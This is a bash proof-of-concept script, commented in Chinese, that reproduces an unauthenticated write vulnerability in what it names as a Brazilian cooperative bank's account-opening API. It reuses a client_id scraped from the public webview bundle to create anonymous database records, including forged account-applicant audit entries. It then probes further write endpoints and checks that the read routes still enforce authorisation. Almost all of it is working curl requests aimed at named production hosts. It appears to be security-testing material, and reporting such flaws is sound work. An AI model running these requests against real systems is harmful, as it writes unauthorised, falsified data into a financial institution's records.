# Facaparte 开户 H5 后端 /faca-parte/publico/v3 —— client_id 型未授权「写入」复现
# 前置：client_id 取自 https://fap-webview.sicoob.com.br/fap-webview/facaparte/1-es2015.<hash>.js
# 红线：写接口只打 1–2 次证明，勿批量写脏数据
set -u
BASE="https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3"
HDR="client_id: faca-parte-externo"
REF="https://fap-webview.sicoob.com.br/"

echo "== [1] 匿名创建一条 MongoDB 文档（核心判据）=="
curl -sk --noproxy '*' -i -X POST "$BASE/acoes/registros" \
  -H "$HDR" \
  -H "Content-Type: application/json" \
  -H "Referer: $REF" -H "Origin: $REF" -H "Accept: application/json" \
  --data '{}'
# 期望: HTTP/1.1 201
# {"_id":"<24hex>","dataAcao":"<当前ISO时间>","__v":0}

echo
echo "== [2] 控制业务字段：idMongo -> 存储字段 idProponente（伪造开户行为审计记录）=="
curl -sk --noproxy '*' -i -X POST "$BASE/acoes/registros" \
  -H "$HDR" \
  -H "Content-Type: application/json" \
  -H "Referer: $REF" -H "Origin: $REF" -H "Accept: application/json" \
  --data '{"idMongo":"sec-test-<随机标识>","idAcao":"x","extra_probe":"pentest_marker"}'
# 期望: 201 {"_id":"<24hex>","dataAcao":"...","idProponente":"sec-test-<随机标识>","idAcao":"x","__v":0}
# 注: idMongo 被白名单映射为 idProponente；自定义字段 extra_probe 被丢弃（无原型污染）

echo
echo "== [3] 同命名空间其它写接口：看是否已进业务层（400/500 而非 401/403）=="
for P in "chaves" "proponentes/1/emails" "cadastros"; do
  curl -sk --noproxy '*' -o /dev/null -w "  POST $P -> %{http_code}\n" -X POST "$BASE/$P" \
    -H "$HDR" -H "Content-Type: application/json" \
    -H "Referer: $REF" -H "Origin: $REF" --data '{}'
done
# 实测: /chaves、/proponentes/{id}/emails -> 400 {"mensagens":[...Proponente não encontrado...]}

echo
echo "== [4] 负控：只读路由仍带鉴权（证明是写面漏挂，不是全站失效）=="
for P in "cadastros" "propostas/proponente/1"; do
  curl -sk --noproxy '*' -o /dev/null -w "  GET $P -> %{http_code}\n" "$BASE/$P" -H "$HDR"
done
# 实测: 403